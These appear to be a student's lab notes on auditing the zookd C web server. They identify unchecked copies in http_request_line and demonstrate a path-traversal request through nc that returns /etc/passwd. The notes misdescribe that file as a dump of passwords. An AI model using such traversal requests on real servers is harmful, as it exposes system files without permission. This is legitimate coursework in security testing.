# Chapter 1

## Investigating the source

zookd.c seems to be the entry point of the application
with http.c being the library it calls into.

seems like a simple for each client start a new instance
process their request return achitecture.

There's only a couple of calls within the main loop.
The project seems to written in retarded C with a
number of running with knives in your hand type of deal.

Found 2 vulns so far within the http_request_line function:
SERVER_PROTOCOL is blindly copied from sp2 resulting in being
able to override any previously set ENV variables possibly
allowing for DELETE commands to be sent - further work needs to
be done here.

This also applies to sp1 as well, but this is more severe as
sp1 serves as the server's request URI, meaning what the server
tries to fetch. This is compounded by the fact that the path is
not at all obfuscated rather it is sent back in the request resulting
in getting the following output:

```bash
oli@oli-laptop:~/Downloads/CIS_2025$ printf "GET /../ HTTP/1.0\r\nHost: localhost:8080\r\nConnection: close\r\n\r\n" | nc localhost 8080
HTTP/1.0 403 Error
Content-Type: text/html

<H1>An error occurred</H1>
No index file in /home/student/lab/../
```

This means we roughly infer where the passwords are stored by running:

```bash
printf "GET /../../../etc/passwd HTTP/1.0\r\nHost: localhost:8080\r\nConnection: close\r\n\r\n" | nc localhost 8080
HTTP/1.0 200 OK
Content-Type: text/html

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:102:105::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:103:106:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
syslog:x:104:111::/home/syslog:/usr/sbin/nologin
_apt:x:105:65534::/nonexistent:/usr/sbin/nologin
tss:x:106:112:TPM software stack,,,:/var/lib/tpm:/bin/false
uuidd:x:107:113::/run/uuidd:/usr/sbin/nologin
tcpdump:x:108:114::/nonexistent:/usr/sbin/nologin
sshd:x:109:65534::/run/sshd:/usr/sbin/nologin
pollinate:x:110:1::/var/cache/pollinate:/bin/false
landscape:x:111:116::/var/lib/landscape:/usr/sbin/nologin
fwupd-refresh:x:112:117:fwupd-refresh user,,,:/run/systemd:/usr/sbin/nologin
student:x:1000:1000:6.5660 student:/home/student:/bin/bash
lxd:x:999:100::/var/snap/lxd/common/lxd:/bin/false
dnsmasq:x:113:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin
lxc-dnsmasq:x:114:121:LXC dnsmasq,,,:/var/lib/lxc:/usr/sbin/nologin
```

and we get a full dump of the passwords present on the server.
